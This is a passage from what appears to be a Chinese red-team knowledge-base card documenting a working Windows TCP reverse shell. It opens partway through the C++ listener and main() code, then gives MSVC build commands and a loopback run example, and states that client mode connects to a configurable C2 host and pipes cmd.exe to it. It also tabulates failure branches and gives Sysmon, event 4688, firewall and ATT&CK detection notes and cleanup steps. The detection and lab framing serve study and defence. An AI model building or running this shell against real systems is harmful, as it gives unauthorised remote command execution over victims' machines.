    if (g_listen_in.stdin_h && g_listen_in.stdin_h != INVALID_HANDLE_VALUE) {
        HANDLE t = CreateThread(nullptr, 0, listener_stdin_thread_proc, nullptr, 0, nullptr);
        if (!t) {
            // 输入线程创建失败时降级为只接收对端输出，仍可作为被动监听骨架使用。
            log_event("WARN", "stdin.thread_failed", 0, "CreateThread for stdin failed: win32=" + std::to_string(GetLastError()),
                      "", remote_addr);
        } else {
            stdin_thread.h = t;
        }
    } else {
        log_event("WARN", "stdin.disabled", 0, "stdin handle unavailable; input direction disabled", "", remote_addr);
    }

    // 主线程循环：select 监听可读后 recv，最多阻塞 200ms 以便响应 Ctrl+C 或输入线程报错。
    int final_rc = 0;
    std::string final_err = "E_OK";
    std::string reason = "peer closed";
    const HANDLE h_out = GetStdHandle(STD_OUTPUT_HANDLE);
    const bool out_valid = (h_out && h_out != INVALID_HANDLE_VALUE);
    long long bytes_down = 0;
    char buf[kIoBufSize];
    for (;;) {
        if (g_stop) { reason = "console stop"; break; }
        if (g_listen_in.send_err.load() != 0) {
            final_rc = 2;
            final_err = "E_NET";
            reason = "stdin send failed";
            break;
        }
        fd_set rf;
        FD_ZERO(&rf);
        FD_SET(cs, &rf);
        timeval tv;
        tv.tv_sec = 0;
        tv.tv_usec = static_cast<long>(kSelectSliceMs * 1000);
        const int sr = select(0, &rf, nullptr, nullptr, &tv);
        if (sr == SOCKET_ERROR) {
            const int e = WSAGetLastError();
            if (e == WSAEINTR) continue;
            final_rc = 2;
            final_err = "E_NET";
            reason = "select failed";
            log_event("ERROR", "forward.error", 2, "select on accepted socket failed: " + wsa_desc(e), "E_NET", remote_addr);
            break;
        }
        if (sr == 0) continue;
        const int n = recv(cs, buf, static_cast<int>(sizeof(buf)), 0);
        if (n > 0) {
            bytes_down += n;
            if (out_valid) {
                DWORD we = 0;
                if (!write_all(h_out, buf, static_cast<size_t>(n), &we)) {
                    final_rc = 2;
                    final_err = "E_INTERNAL";
                    reason = "stdout write failed";
                    log_event("ERROR", "forward.error", 2, "WriteFile to local stdout failed: win32=" + std::to_string(we),
                              "E_INTERNAL", remote_addr);
                    break;
                }
            }
            continue;
        }
        if (n == 0) {
            log_event("INFO", "forward.peer_eof", 0, "peer closed connection (recv=0)", "", remote_addr, bytes_down);
            reason = "peer closed";
            break;
        }
        const int e = WSAGetLastError();
        if (g_stop) { reason = "console stop"; break; }
        final_rc = 2;
        final_err = "E_NET";
        reason = "recv failed";
        log_event("ERROR", "forward.error", 2, "recv from peer failed: " + wsa_desc(e), "E_NET", remote_addr, bytes_down);
        break;
    }

    // 5) 清理：置停止标志，取消 stdin 线程阻塞的同步读，再关闭套接字。
    g_listen_in.stop.store(1);
    if (stdin_thread) {
        // CancelSynchronousIo 需要 THREAD_TERMINATE 权限（CreateThread 返回的句柄具备）；
        // 线程若已自然结束，调用返回失败且 ERROR_NOT_FOUND，可忽略。
        CancelSynchronousIo(stdin_thread.h);
        if (WaitForSingleObject(stdin_thread.h, 2000) != WAIT_OBJECT_0) {
            // 超时也继续收尾：关闭线程句柄不会终止线程；stdin 线程只使用标准输入句柄与全局状态，
            // 主线程返回后由进程退出回收该线程。
            log_event("WARN", "stdin.cancel_timeout", 0, "stdin reader thread did not stop within 2000 ms", "", remote_addr);
        }
    }
    shutdown(cs, SD_BOTH);
    peer_sock.reset();
    const long long up = g_listen_in.bytes_up.load();
    const long long total = bytes_down + up;
    log_event(final_rc == 0 ? "INFO" : "ERROR", "session.end", final_rc,
              "session ended: reason=" + reason + " downlink_bytes=" + std::to_string(bytes_down) +
                  " uplink_bytes=" + std::to_string(up),
              final_err, remote_addr, total, static_cast<long long>(monotonic_ms() - listen_start));
    return final_rc;
}

}  // namespace

int main(int argc, char** argv) {
    try {
        const Config cfg = load_config(argc, argv);
        if (cfg.help) {
            print_usage();
            return 0;
        }
        // 记录合并后的配置（不含任何凭据；shell 命令行是本机靶场配置）。
        std::string loaded = "config loaded: mode=" + cfg.mode + " c2_host=" + cfg.c2_host +
                             " c2_port=" + std::to_string(cfg.c2_port);
        if (cfg.mode == "listen") {
            loaded += " listen_host=" + cfg.listen_host;
        } else {
            loaded += " connect_timeout_ms=" + std::to_string(cfg.connect_timeout_ms) + " shell=" + cfg.shell_cmd;
        }
        log_event("INFO", "config.loaded", 0, loaded);

        // 控制台 Ctrl+C / Ctrl+Break / 关闭事件只置停止标志，不在处理函数里做清理。
        if (!SetConsoleCtrlHandler(ctrl_handler, TRUE)) {
            log_event("WARN", "ctrl.handler_failed", 0, "SetConsoleCtrlHandler failed: win32=" + std::to_string(GetLastError()));
        }

        // WSAStartup 必须是第一个 Winsock 调用；失败直接返回 WSA 错误码（不依赖 WSAGetLastError）。
        WSADATA wsa{};
        const int wr = WSAStartup(MAKEWORD(2, 2), &wsa);
        if (wr != 0) fatal(2, "E_NET", "WSAStartup failed: code " + std::to_string(wr));
        g_wsa_started = true;
        // 确认协商到的版本为 2.2；不满足时按官方示例先 WSACleanup 再退出。
        if (LOBYTE(wsa.wVersion) != 2 || HIBYTE(wsa.wVersion) != 2) {
            WSACleanup();
            g_wsa_started = false;
            fatal(2, "E_NET", "Winsock 2.2 is not available");
        }
        log_event("INFO", "wsa.ready", 0, "WSAStartup negotiated Winsock 2.2");

        int rc = 0;
        if (cfg.mode == "listen") rc = run_listen(cfg);
        else rc = run_client(cfg);

        WSACleanup();  // 与成功的 WSAStartup 成对调用
        g_wsa_started = false;
        return rc;
    } catch (const Fatal& f) {
        log_event("ERROR", "fatal", f.code, f.msg, f.err);
        if (g_wsa_started) WSACleanup();
        return f.code;
    } catch (const std::exception& e) {
        log_event("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL");
        if (g_wsa_started) WSACleanup();
        return 2;
    }
}
```
条件：仅在已授权隔离靶场或以 `127.0.0.1` 回环对自有进程自测；client 模式会主动向 `<C2_HOST>:<C2_PORT>` 建立出站 TCP 并调用 `CreateProcessW` 启动 `--shell` 指定的命令（默认 `cmd.exe /Q /D /K`），属于会执行本地命令的代码；无鉴权、无加密，不得对真实目标或公网地址运行，不得把 `--c2-host` 指向未授权主机。
检测/噪声：连接阶段只产生一次出站 TCP 连接与一次子进程创建；会话期间为持续的双向明文流量与本机 JSON Lines 日志。主机与网络侧观测见「对应检测观测」；靶场规则需按自有进程路径、`--shell` 与目标端口加白名单核对误报。

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /DUNICODE /D_UNICODE /DCSKF_C2_HOST_DEFAULT=\"127.0.0.1\" /DCSKF_C2_PORT_DEFAULT=4444 /DCSKF_LISTEN_HOST_DEFAULT=\"127.0.0.1\" TCP反向Shell.cpp ws2_32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；`#pragma comment(lib, "ws2_32.lib")` 也会链接同一库；输出 `TCP反向Shell.exe`，编译产物不提交；Bash 下把字符串宏值改成单引号包住的形式 `-DCSKF_C2_HOST_DEFAULT='"127.0.0.1"'`）。

本机验证说明：本机具备 MSVC `cl` 19.44.35228（x64，VS 2022 17.14 工具集目录，未调用 `vcvars64.bat`，手工设置 `INCLUDE`/`LIB` 指向该 MSVC 与 Windows SDK 10.0.22621）和 MinGW-w64 `g++` 16.1.0。使用与上面等价的 MSVC 参数对同一源码（临时文件名为 `tcpreverse.cpp`）编译通过且 0 warning；另以 `g++ -std=c++17 -Wall -Wextra -O2` 编译通过。只在 `127.0.0.1` 的 `4444`–`4455` 回环端口用自备临时 Python 标准库脚本对 MSVC 与 MinGW 产物做自测：默认 `cmd.exe /Q /D /K` 往返 `echo` 回显、`exit` 后两端退出 0、日志为合法 JSON Lines；`--shell "cmd.exe /Q /D /C echo ..."` 单次命令输出回传；对端半关闭（FIN）后仍把剩余输出发完并退出 0；对端 RST 退出 2（`E_NET`）；未知参数、非法端口、非法模式、超时越界、空 `--shell` 退出 1；`CSKF_C2_PORT=abc` 退出 3；回环未监听端口默认 5000 ms 下约 2 秒后返回 `WSAECONNREFUSED (10061)` 退出 2（`E_NET`），`--connect-timeout-ms 300` 时由自身定时器返回 `WSAETIMEDOUT (10060)` 退出 2（`E_TIMEOUT`）；同端口重复 `bind` 返回 `WSAEADDRINUSE (10048)` 退出 2；不存在的 `--shell` 返回 `ERROR_FILE_NOT_FOUND` 退出 1（`E_NOT_FOUND`）；Ctrl+Break 在监听等待、监听中继与客户端会话三种阶段均清理退出 0。未触发 `4 E_PERM` 分支，未做双机隔离网段、真实防火墙日志与 Sysmon 采集实测；临时源码、脚本、二进制与日志已删除，证据状态按交付要求记为「文档核对」。

隔离靶场回环运行示例（Bash 或 PowerShell 均可，仅在本机回环验证；产物不提交）：先在一个终端执行 `./TCP反向Shell.exe --mode listen --listen-host 127.0.0.1 --c2-port 4444`，再在另一个终端执行 `./TCP反向Shell.exe --mode client --c2-host 127.0.0.1 --c2-port 4444`；在监听终端输入 `echo lab` 回车可见回显，输入 `exit` 回车后客户端子进程退出，监听端收到对端 FIN 记为 `forward.peer_eof` 并退出 0。若需非回环地址，只在隔离靶场把 `<C2_HOST>` 与 `<LISTEN_HOST>` 换为靶场私网地址并配置防火墙，结束后关闭监听并核对。

## 预期行为与失败分支

正常链路（client 模式）：`config.loaded`（`mode=client`、主机、端口、超时与 `--shell`）→ `WSAStartup(MAKEWORD(2,2))` 并确认 `wVersion` 为 2.2（`wsa.ready`）→ `getaddrinfo` 解析 `<C2_HOST>` → `socket` → `ioctlsocket(FIONBIO=1)` → 非阻塞 `connect` → `select` 检查 `writefds`/`exceptfds` 并用 `getsockopt(SO_ERROR)` 判定结果（`connect.ok`，`duration_ms` 为建连耗时）→ 恢复阻塞模式 → 3 次 `CreatePipe`（`pipe.created`）→ 对父进程保留的 stdin 写端、stdout 读端、stderr 读端调用 `SetHandleInformation(HANDLE_FLAG_INHERIT, 0)` → `InitializeProcThreadAttributeList` + `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_HANDLE_LIST)` 只列入子进程 3 个管道端 → `STARTUPINFOEXW` 设置 `STARTF_USESTDHANDLES` 与 `hStdInput`/`hStdOutput`/`hStdError` → `CreateProcessW(..., TRUE, CREATE_NO_WINDOW | EXTENDED_STARTUPINFO_PRESENT, ...)`（`process.created`，`pid=`）→ 父进程关闭子进程端句柄，启动 1 个下行线程与 2 个上行线程（`forward.start`）→ 监听端（listen 模式：`listen.ready` → `accept.ok` → 中继）与本程序交换明文字节。监听端收到 FIN 后 `forward.peer_eof` 并关闭子进程 stdin 写端，默认 `cmd.exe` 读到 EOF 后退出（`process.exited`，`child_code=0`），上行线程收完 stdout/stderr 后由最后结束者 `shutdown(SD_SEND)`，主线程关闭套接字并记 `session.end`、退出 0。监听端在 `accept` 成功后立刻关闭监听套接字，对端连接存活期间端口已释放；对端关闭后监听进程退出 0。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 未知参数、缺值、`--mode` 非 `client`/`listen`、`--help` 以外语法错误 | 立即退出，不调用 Winsock | 1 | `E_ARG`（`fatal`） |
| 主机格式非法、`--shell` 为空/超 8192 字节/非 UTF-8、端口或超时越界、命令行数字非十进制 | 立即退出 | 1 | `E_ARG`（`fatal`） |
| `CSKF_C2_PORT` 非十进制整数 | 立即退出 | 3 | `E_VERIFY`（`fatal`） |
| `--help` | 打印用法到 stdout | 0 | 无 |
| `WSAStartup` 返回非 0，或协商版本不是 2.2 | 未成功版本先 `WSACleanup` 再退出；已启动的异常路径由 `main` 补 `WSACleanup` | 2 | `E_NET`（`fatal`） |
| `getaddrinfo` 失败（`<C2_HOST>` 无法解析或 `<LISTEN_HOST>` 无效） | `connect.fail` 或 `listen.fail` 后退出 | 2 | `E_NET` |
| `socket` 创建失败（所有地址族都失败） | 记录最后一个 WSA 错误后退出 | 2 | `E_NET`（`connect.fail` 或 `bind.fail`） |
| listen：`bind` 返回 `WSAEADDRINUSE`（端口被占用） | 尝试完解析出的地址后 `bind.fail` 退出 | 2 | `E_NET`，`msg` 带 `port already in use` |
| listen：`bind` 返回 `WSAEACCES` | `bind.fail` 退出（特权端口或 ACL 限制） | 4 | `E_PERM` |
| listen：`bind` 返回 `WSAEADDRNOTAVAIL`（地址不属于本机） | `bind.fail` 退出 | 1 | `E_ARG` |
| listen：`listen` 失败 | `listen.fail` 退出 | 2 | `E_NET` |
| listen：`accept` 前 `select` 返回错误（非 `WSAEINTR`） | `accept.fail` 退出 | 2 | `E_NET` |
| listen：`accept` 返回 `WSAEWOULDBLOCK`/`WSAECONNRESET`/`WSAEINTR`（对端在 accept 前中止等） | `accept.retry` 告警后继续等待下一个连接 | — | `WARN`，不退出 |
| listen：`accept` 其他错误 | `accept.fail` 退出 | 2 | `E_NET` |
| listen：stdin 不可用（无标准输入句柄）或 stdin 线程创建失败 | `stdin.disabled` 或 `stdin.thread_failed` 告警，降级为只接收对端输出 | — | `WARN`，会话继续 |
| listen：写本地 stdout 失败 | `forward.error` 后收尾退出 | 2 | `E_INTERNAL` |
| client：`connect` 返回 `WSAECONNREFUSED`/不可达/重置等（非超时） | `connect.fail` 退出；`select` 与 `SO_ERROR` 判定的具体 WSA 错误写入 `msg` | 2 | `E_NET` |
| client：等待超过 `--connect-timeout-ms`（自身定时器置 `WSAETIMEDOUT`，或系统报 `WSAETIMEDOUT`） | `connect.fail` 退出；本机回环实测默认 5000 ms 下约 2 秒收到 `WSAECONNREFUSED (10061)`，缩短到 300 ms 时自身定时器先到并报 `WSAETIMEDOUT (10060)` | 2 | `E_TIMEOUT` |
| client：等待建连期间 Ctrl+C/Ctrl+Break | 不再继续连接，记 `session.end` 后退出；无子进程与管道创建 | 0 | `E_OK`，`msg` 含 `cancelled during connect` |
| client：`socket`/`ioctlsocket(FIONBIO)` 恢复阻塞失败 | 尝试下一地址或关闭套接字后 `fatal` | 2 | `E_NET` |
| `CreatePipe` 失败 | `ERROR_ACCESS_DENIED` 记 `E_PERM`，其余记 `E_INTERNAL`；已建管道由 RAII 关闭，套接字随栈展开关闭 | 4 或 2 | `E_PERM` 或 `E_INTERNAL` |
| `SetHandleInformation`、属性列表初始化/更新、`CreateEventW` 失败 | 清理已建句柄/子进程并退出 | 2 | `E_INTERNAL` |
| `CreateProcessW` 返回 `ERROR_FILE_NOT_FOUND`/`ERROR_PATH_NOT_FOUND`（`--shell` 程序不存在） | 关闭已建管道与套接字后退出；监听端看到对端 FIN 正常退出 0 | 1 | `E_NOT_FOUND` |
| `CreateProcessW` 返回 `ERROR_ACCESS_DENIED` | 同上清理后退出 | 4 | `E_PERM` |
| `CreateProcessW` 其他错误 | 同上清理后退出 | 2 | `E_INTERNAL` |
| `CreateThread` 失败 | `shutdown(SD_BOTH)`、`TerminateProcess` 子进程、等待已启动线程后退出 | 2 | `E_INTERNAL` |
| 对端优雅关闭（FIN）：client 下行 `recv` 返回 0 | `forward.peer_eof`，关闭子进程 stdin 写端；主线程给子进程最多 2000 ms 响应 EOF 并退出（`process.exited`），随后等待上行线程把剩余输出发完（最多 3000 ms）再关闭套接字 | 0 | `E_OK`；若 2000 ms 内子进程不退出则 `TerminateProcess`，`reason=peer closed, child terminated`，仍退出 0 |
| 对端优雅关闭（FIN）：listen 主线程 `recv` 返回 0 | `forward.peer_eof`，取消 stdin 线程阻塞读，关闭套接字 | 0 | `E_OK` |
| 对端只半关闭发送方向（`shutdown(SD_SEND)`）：client 视角同 FIN | 子进程 stdin 收到 EOF；已排队命令执行完后子进程退出，输出仍经上行线程发送并 FIN | 0 | `E_OK`；若子进程 2000 ms 内未退出则被强制结束，长耗时命令会被截断（已知限制） |
| 对端半关闭：listen 的 stdin 到达 EOF | `stdin.eof` 后仅 `shutdown(SD_SEND)` 半关闭发送方向，主线程继续 `recv` 直到对端 FIN | 0 | `E_OK` |
| 会话中对端 RST 或上行 `send` 失败 | 下行记录 `forward.error`（`WSAECONNRESET` 等）并置位 `peer_closed_event`；主线程 2000 ms 内等子进程退出，否则 `TerminateProcess`；上行不再发送 FIN | 2 | `E_NET`，`session.end` 带 `last_wsa=` |
| 子进程自行退出（输入 `exit`、一次性 `/C` 命令结束或外部终止） | stdout/stderr 读到 `ERROR_BROKEN_PIPE` → `forward.stream_eof`；最后结束的上行线程 `shutdown(SD_SEND)` 并置位完成事件；主线程 `process.exited`（`code=`）后关闭套接字并退出 | 0 | `E_OK` |
| stdout/stderr 管道读端 `ReadFile` 被主动关闭打断 | 停止标志已置位，静默退出线程，不记网络错误 | — | 无 |
| 子进程关闭 stdin 读端（下行 `WriteFile` 返回 `ERROR_BROKEN_PIPE`/`ERROR_NO_DATA`） | `forward.stdin_closed`，下行线程关闭 stdin 写端并退出，上行仍继续 | — | `INFO` |
| Ctrl+C/Ctrl+Break：监听等待 `accept` | `session.end`（`console stop`）后退出 | 0 | `E_OK` |
| Ctrl+C/Ctrl+Break：监听中继或客户端会话 | 置停止标志，取消 stdin 线程阻塞读（`CancelSynchronousIo`），终止仍在运行的子进程（`child_code=1`），等待工作线程最多 3 秒后回收，关闭套接字 | 0 | `E_OK`，`session.end` `reason=console stop`；超时只记 `WARN`（`forward.uplink_timeout`/`forward.downlink_timeout`/`stdin.cancel_timeout`） |
| 管道死锁/背压 | 下行 `WriteFile` 写子进程 stdin 管道、上行 `ReadFile` 与 `send` 均为同步阻塞，未设置收发超时。若子进程不读 stdin 且管道缓冲（系统默认，`CreatePipe` 的 `nSize=0`）写满，下行线程会阻塞在 `WriteFile`；若对端也不读套接字，上行线程会阻塞在 `send`，上行线程互斥锁使另一条流也等待，整个会话停住 | — | 症状：无新日志、命令无响应；恢复手段为对端恢复读取、关闭对端或 Ctrl+C/Ctrl+Break 触发 `shutdown` 与 `TerminateProcess` 解除阻塞；不做自动超时中断 |

保留的差异与边界（便于与小模型或后续卡对接）：

- 本卡是旧式裸 TCP 通道，**不复用 D03 信封与 D04 HTTP API**：线上没有 4 字节长度前缀、`v/type/sid/tid/seq/total/enc/ts/data` 字段，也没有 TLS、鉴权、编码或分片；日志中 `session_id`/`task_id` 恒为空串。需要任务信封的通道请改用与 D03/D04 对齐的卡（如 R-C2X-01、R-C2X-52、R-C2X-69）。
- 本卡不读取 JSON 配置文件（`cskf.json` 层未实现，`--config` 按未知参数退出 1），只实现 `命令行 > CSKF_* 环境变量 > 编译宏` 三层；`<C2_PORT>` 默认 `4444` 是卡内回环默认值，与 D02 通用默认 `8443` 不同。
- 监听端只 `accept` 一个连接后退出，不并发服务多个对端；client 模式只处理一个会话，不重连、不重试、不做指数退避。
- 会话建立后不设置 socket 收发超时，管道与套接字按 TCP 背压阻塞；对端半关闭后只给子进程 2000 ms 宽限，长耗时命令会被终止；这些限制已在预期行为中列出，属于教学骨架的已知边界。
- `--shell` 默认仅指向系统自带的 `cmd.exe`，用于隔离靶场演示交互式命令外壳；程序不负责清理 `cmd.exe` 可能创建的文件、网络连接或持久化配置，靶场应在快照内运行并在结束后回滚。

## 对应检测观测

以下观测点按官方文档与库内检测资料整理，本卡只在回环自测过功能与日志格式，未在真实 EDR、Sysmon、防火墙日志或双机隔离靶场采集，具体字段命中条件与告警阈值需在隔离靶场按 D15/D16 核对后回填；库内专门的 C2 网络/主机检测映射（R-C2X-D15、R-C2X-D16）尚未入库，写卡时回填。

- **Sysmon 事件 ID 1（ProcessCreate）**：client 模式下出现父进程 `TCP反向Shell.exe`（`ParentImage` 为自建程序路径，`ParentCommandLine` 含 `--mode client`、`--c2-host`、`--c2-port`，可能含 `--shell`）创建子进程 `cmd.exe`（`Image` 以 `\cmd.exe` 结尾，`CommandLine` 为 `cmd.exe /Q /D /K` 或 `--shell` 配置值）；字段包括 `ProcessGuid`、`ProcessId`、`Image`、`CommandLine`、`ParentImage`、`ParentCommandLine`、`User`、`CurrentDirectory`。`CREATE_NO_WINDOW` 只是不创建可见控制台窗口，事件仍应记录；`--shell` 可改为其他命令，检测应按“非交互父进程 + 带 `/Q /D /K` 或 `/C` 的 `cmd.exe`”与工程白名单比对，不能把 `/Q /D /K` 当唯一判据。Sysmon 下载页把 ProcessCreate 的筛选字段列为 `Image`、`CommandLine`、`ParentImage`（见文末官方链接）。
- **Sysmon 事件 ID 3（NetworkConnect，默认禁用）**：官方 Sysmon 事件文档说明该事件记录进程发起的 TCP/UDP 连接、默认关闭，需在配置中显式启用；下载页列出的筛选字段为 `Image`、`DestinationIp`、`DestinationPort`。client 模式在会话开始时产生一条出站 TCP 记录：`Image` 为 `TCP反向Shell.exe`、`Protocol` 为 `tcp`、`Initiated` 为 `true`、`SourceIp` 为靶机地址、`SourcePort` 为临时端口、`DestinationIp` 为 `<C2_HOST>`（回环自测为 `127.0.0.1`）、`DestinationPort` 为 `<C2_PORT>`（默认 4444）。若 `--c2-host` 用域名则同时出现事件 ID 22（DnsQuery，字段 `QueryName`、`QueryResults`、`Image`、`ProcessId`）；默认 `127.0.0.1` 是 IP 字面量，不产生 DNS 查询。监听端 `accept` 的入站连接是否也生成事件 3 随 Sysmon 版本与配置不同，排查时以 client 侧出站事件和本程序两端日志互相对照，监听侧缺失不应当作无连接；具体行为写卡时回填。
- **Security 4688（新进程创建）**：需启用“审核进程创建”策略；默认 `Process Command Line` 字段为空，必须在组策略“管理模板 → 系统 → 审核进程创建 → 在进程创建事件中包括命令行”开启后才有命令行（见 Microsoft Learn 4688 页）。开启后事件字段 `NewProcessName` 为 `cmd.exe` 全路径、`CreatorProcessName`（版本 2，Windows 10 起）为 `TCP反向Shell.exe`、`Process Command Line` 为 `cmd.exe /Q /D /K` 或 `--shell` 值、`NewProcessId`/`ProcessId`（以十六进制显示，对应 `process.created` 日志中的十进制 PID）、`TokenElevationType`、`MandatoryLabel`。库内字段读法见 [按 XML 字段名读取 Windows 4688 进程事件](../../../../Windows/基础与实践/按 XML 字段名读取 Windows 4688 进程事件.md) 与 [为 4688 PowerShell 筛选规则写清 Sigma 字段前提](../../../../检测响应/Sigma规则/为 4688 PowerShell 筛选规则写清 Sigma 字段前提.md)；事件字段与版本差异以官方页为准。
- **Windows 防火墙日志**：默认不记录允许连接，可用 `netsh advfirewall set allprofiles logging allowedconnections enable` 与 `droppedconnections enable` 开启（关闭用 `disable`），默认日志位于 `%windir%\system32\logfiles\firewall\pfirewall.log`，也可改用带配置文件后缀的日志名；目录与文件需授予 `NT SERVICE\mpssvc` 权限（见 Microsoft Learn“Configure Windows Firewall logging”）。开启后日志按文件头 `#Fields:` 记录连接动作、协议、源/目的 IP 与端口和 TCP 标志位；client 侧表现为靶机向 `<C2_HOST>:<C2_PORT>` 的一次 TCP 允许（或丢弃）记录，监听侧为对应入站端口。回环 `127.0.0.1` 流量通常不经外部网卡过滤，未必出现在 `pfirewall.log`，需要防火墙日志证据时应在双机隔离靶场网段核对；测试后恢复原日志策略并删除导出的日志副本。
- **明文流与协议特征**：无 TLS ClientHello、无证书与 SNI、无 JA3/JA4 可算；无 HTTP 请求行与头部、无 D03 长度前缀与 JSON 信封（抓包载荷中看不到 `{"v":1,"type":` 等字段）。特征为到 4444 或配置端口的裸 TCP 长连接：握手 SYN → SYN/ACK → ACK，随后出现可打印文本的 shell 提示符与回显（英文系统为 `Microsoft Windows [Version ...]` 与 `C:\...>`，本地化系统为对应语言提示符），命令与输出均为明文，抓包可直接读出 `echo`、`exit` 等命令；交互期间为小包、双向、间隔不定的 PSH/ACK，结束阶段可见 FIN 半关闭或 RST。Zeek `conn.log` 中该连接通常没有识别出的应用层 `service`，Suricata 无应用层解析器命中；若在隔离靶场用明文抓包验证，应只保存脱敏后的少量统计，不把完整明文归档进正式库。监听端 stdin 输入与 stdout 输出同样为明文，Wireshark 等抓包工具在授权靶场网卡上可直接看到 shell 交互内容。
- **本程序自产日志**：`connect.ok`/`process.created`/`forward.start` 在会话开始各出现一次；`forward.peer_eof` 与 `process.exited`/`session.end` 在会话结束出现；`session.end` 的 `downlink_bytes`/`uplink_bytes`/`bytes` 可与防火墙、Sysmon 3 的时间窗口和 Zeek/抓包字节数对照；listen 端 `listen.ready`→`accept.ok remote_addr=<对端IP:端口>`→`session.end` 可确定监听端口与对端临时端口。日志写到 `stderr`，若被重定向到文件，文件创建/写入时段可见 Sysmon 11（FileCreate）记录（属于用户重定向行为，不是程序自己写盘）。
- **ATT&CK 回填**：`T1059.003`（Windows Command Shell，执行战术；官方页明确列出交互式滥用 `cmd.exe` 并通过 C2 通道转发输入输出，与本卡行为一致）；`T1095`（Non-Application Layer Protocol，命令与控制战术；官方页涵盖 TCP 套接字等非应用层协议，适合本卡裸 TCP 流）；`T1571`（Non-Standard Port；使用 4444 等非标准服务端口）；`T1041`（Exfiltration Over C2 Channel；若通过同一裸 TCP 会话外传数据）。**不以 `T1071` 回填**：T1071 是应用层协议（其子技术为 Web、文件传输、邮件、DNS、发布订阅协议），本卡没有应用层协议封装，故按 T1095 归类。库内衔接资料：[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)（§1 观测层次总表含防火墙日志/出口代理，§3 规则方向）、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)（出站与回连路径、停用与清理）、[Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[Sysinternals：Sysmon 与 AccessChk 官方手册](../../../../参考资料/来源说明/Sysinternals：Sysmon 与 AccessChk 官方手册.md)。Sysmon 事件 3 默认关闭与事件 1/7/11/22 定义见 [Sysmon 事件（Microsoft Learn）](https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events)，事件筛选字段见 [Microsoft Sysinternals：Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)。

## 清理与回滚

- 停止进程：前台运行时按一次 Ctrl+C 或 Ctrl+Break，程序在 ≤200 ms 的等待分片内检查到停止标志，取消 stdin 线程阻塞读、终止仍在运行的子进程、关闭套接字与管道，写 `session.end` 后退出 0；若进程已无响应，用 `taskkill /IM TCP反向Shell.exe /F` 仅结束自建程序，再用 `tasklist | findstr /I TCP反向Shell` 确认无残留。
- 清理子进程：`cmd.exe` 只应清理本卡启动的那个实例。用 `process.created` 日志中的 `pid=` 或 Sysmon 事件 1 的 `ParentProcessGuid` 定位子进程，执行 `taskkill /PID 12345 /F`（12345 为示意，替换为记录到的子进程 PID），或用 `Get-CimInstance Win32_Process -Filter "Name='cmd.exe'"` 按 `ParentProcessId` 筛选出父进程为该自建程序的项后按 PID 结束；不要对系统里其他 `cmd.exe` 执行按映像名批量结束。
- 确认端口释放：`Get-NetTCPConnection -LocalPort 4444 -State Listen -ErrorAction SilentlyContinue` 应无输出，`netstat -ano | findstr :4444` 不应再有监听行（若出现 `TIME_WAIT` 属 TCP 正常回收，不等同于仍在监听）；监听端在 `accept` 后已关闭监听套接字，进程退出后端口必然释放。若改过端口，把命令中的 4444 换成实际值。
- 删除临时产物与日志：删除编译生成的 `TCP反向Shell.exe`、`TCP反向Shell.obj`、为测试重定向的日志文件（如 `tcprevshell.jsonl`）以及临时测试脚本、临时源码副本与手工测试用的 `cskf` 配置；确认工作目录与仓库里没有二进制、日志与测试脚本，只保留 `知识库/网络流量/控制通道与远程任务/代码卡/channel/TCP反向Shell.md` 这一张卡（源码已内嵌在卡中）。
- 清理环境变量与系统观测改动：`CSKF_C2_HOST`、`CSKF_C2_PORT`、`CSKF_LISTEN_HOST` 只在测试 shell 中临时设置，用 `unset CSKF_C2_HOST CSKF_C2_PORT CSKF_LISTEN_HOST`（Bash）或 `Remove-Item Env:CSKF_*`（PowerShell）清除，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。若测试时开启过防火墙连接日志，用 `netsh advfirewall set allprofiles logging allowedconnections disable` 与 `netsh advfirewall set allprofiles logging droppedconnections disable` 恢复默认关闭状态，删除导出的 `pfirewall.log` 副本，并核对日志目录权限未被改动。若测试时临时启用过 Sysmon 事件 3 或调整过 Sysmon 配置，用 `sysmon -c` 载入测试前保存的配置或回滚到快照并重启 Sysmon 服务，删除采集到的 evtx 副本。本卡自身不写注册表、不装服务、不创建计划任务与启动项，无需额外卸载。
- 快照回滚与复验：关闭靶场虚拟机并恢复到测试前快照（这是最稳妥的回滚方式）；恢复后确认 `tasklist` 无 `TCP反向Shell.exe` 与残留子 `cmd.exe`、目标端口无监听、测试目录无上述临时文件、`pfirewall.log` 无本次实验新增条目、Sysmon 配置与测试前一致，且 `CSKF_*` 环境变量在新会话中为空。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：仅作对照，本卡为裸 TCP 通道，不复用其长度前缀帧与任务信封。
- [自研 HTTP(S) C2 服务端 API 契约](../server/API契约.md)（R-C2X-D04）：仅作对照，本卡不实现 `/register`、`/poll`、`/result`。
- [控制通道与远程任务代码卡 README](../README.md)：目录导航、`channel/` 子目录用途与 R-C2X-06 的一句话用途（本次交付按限制只写卡文件，未改 README 与交接表）。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-06 需求行、使用说明与完成标准。
